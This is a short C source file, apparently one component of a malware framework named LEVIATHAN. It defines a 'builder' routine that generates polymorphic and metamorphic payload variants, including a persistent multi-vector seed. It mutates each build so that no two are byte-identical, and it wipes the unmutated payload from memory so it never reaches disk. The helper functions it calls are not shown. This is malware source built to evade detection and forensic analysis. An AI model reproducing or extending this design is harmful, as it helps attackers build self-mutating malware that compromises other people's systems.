/*
 * LEVIATHAN — BUILDER (Tier 1, Command)
 * Assembles three payload flavors per cycle:
 *   1. flash       — minimal one-shot delivery stub
 *   2. seed        — full persistent multi-vector seed
 *   3. metamorphic — re-mutated form of the previous build
 *
 * Every variant is byte-different from the previous via poly_mutate.
 * The naked payload is wiped from memory before returning — the
 * devourer pulls it from the builder's in-memory queue, never disk.
 */

#include "../include/roles.h"

extern void poly_mutate(u8 *code, u32 size);

void lv_role_builder(void) {
    lv_builder_seed_assemble();
    lv_builder_flash_create();

    u32 out_size = 0;
    u8 *seed = lv_builder_polyglot_generate(&out_size);
    if (seed && out_size) {
        lv_builder_metamorphic_mutate(seed, out_size);
        poly_mutate(seed, out_size);
        LV_ZERO_MEM(seed, out_size);
    }

    g_state.mod_count = (g_state.mod_count + 1) & 0xFFFFFF;
}
